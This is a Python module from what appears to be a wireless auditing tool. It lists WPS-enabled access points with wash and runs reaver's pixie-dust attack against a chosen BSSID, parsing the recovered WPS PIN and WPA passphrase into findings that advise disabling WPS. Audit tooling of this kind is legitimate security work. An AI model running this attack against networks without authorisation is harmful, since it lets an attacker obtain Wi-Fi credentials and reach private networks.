"""WPS discovery and pixie-dust attacks.

``wash`` lists WPS-enabled access points and whether they are locked. ``reaver``
in pixie-dust mode (-K 1) recovers the PIN offline in seconds on many chipsets,
which is the single biggest gap NOX had compared to Airgeddon and Wifite2.
"""

from __future__ import annotations

import time
from typing import List

from ..findings import Finding
from ..runner import Command, Result
from .base import Module, ModuleContext, TargetModule


def parse_wash(text: str) -> List[dict]:
    networks: List[dict] = []
    for line in text.splitlines():
        parts = line.split()
        if len(parts) < 5 or ":" not in parts[0]:
            continue
        bssid = parts[0]
        if len(bssid.split(":")) != 6:
            continue
        networks.append(
            {
                "bssid": bssid,
                "channel": parts[1],
                "signal": parts[2],
                "wps": parts[3],
                "locked": parts[4],
                "vendor": parts[5] if len(parts) > 5 else "",
                "essid": " ".join(parts[6:]) if len(parts) > 6 else "",
            }
        )
    return networks


class WpsScanModule(Module):
    name = "wps"
    description = "Find WPS-enabled access points with wash"
    feature = "wps"
    requires = ("wash",)

    def plan(self, ctx: ModuleContext) -> List[Command]:
        output = ctx.path(f"wash-{time.strftime('%Y%m%d-%H%M%S')}.txt")
        ctx.wash_output = output  # type: ignore[attr-defined]
        return [
            Command(
                ["wash", "-i", ctx.config.interface, "-o", str(output)],
                timeout=ctx.config.limit("capture_seconds"),
                note="wash WPS discovery",
            )
        ]

    def interpret(self, ctx: ModuleContext, results: List[Result]) -> List[Finding]:
        if ctx.config.dry_run:
            return []
        output = getattr(ctx, "wash_output")
        text = output.read_text(encoding="utf-8", errors="replace") if output.exists() else (results[0].stdout if results else "")
        networks = parse_wash(text)
        if output.exists():
            ctx.register_capture("wash-output", output)
        return [
            Finding(
                severity="high",
                title=f"WPS enabled: {network['essid'] or network['bssid']}",
                detail=(
                    f"{network['bssid']} channel {network['channel']} advertises WPS "
                    f"({network['wps']}, locked: {network['locked']}). Disable WPS or prefer WPA3."
                ),
                target=network["bssid"],
                evidence=network["wps"],
            )
            for network in networks
            if "lock" not in network["locked"].lower() or "no" in network["locked"].lower()
        ]


class WpsPixieModule(TargetModule):
    name = "wps-pixie"
    description = "Pixie-dust WPS PIN recovery with reaver"
    feature = "wps"
    requires = ("reaver",)

    def plan(self, ctx: ModuleContext) -> List[Command]:
        target = ctx.target
        assert target is not None
        log = ctx.path(f"reaver-{target.bssid.replace(':', '')}.log")
        ctx.log(f"wps-pixie: attacking {target.bssid} on channel {target.channel}")
        return [
            Command(
                [
                    "reaver",
                    "-i",
                    ctx.config.interface,
                    "-b",
                    target.bssid,
                    "-c",
                    str(target.channel or "1"),
                    "-K",
                    "1",
                    "-vv",
                    "-o",
                    str(log),
                ],
                timeout=min(600.0, ctx.config.limit("capture_seconds") * 5),
                note="reaver pixie dust (-K 1)",
            )
        ]

    def interpret(self, ctx: ModuleContext, results: List[Result]) -> List[Finding]:
        if ctx.config.dry_run or not results:
            return []
        text = f"{results[0].stdout}\n{results[0].stderr}"
        if "WPS PIN:" not in text and "WPA PSK:" not in text:
            return []
        pin = ""
        psk = ""
        for line in text.splitlines():
            if "WPS PIN:" in line:
                pin = line.split("WPS PIN:")[-1].strip()
            if "WPA PSK:" in line:
                psk = line.split("WPA PSK:")[-1].strip()
        return [
            Finding(
                severity="critical",
                title="WPS PIN recovered (pixie dust)",
                detail=f"PIN {pin or 'recovered'} for {ctx.target.bssid}. The WPS implementation is vulnerable; disable WPS.",
                target=ctx.target.bssid if ctx.target else "",
                evidence=f"PSK length {len(psk)}" if psk else "PIN only",
            )
        ]
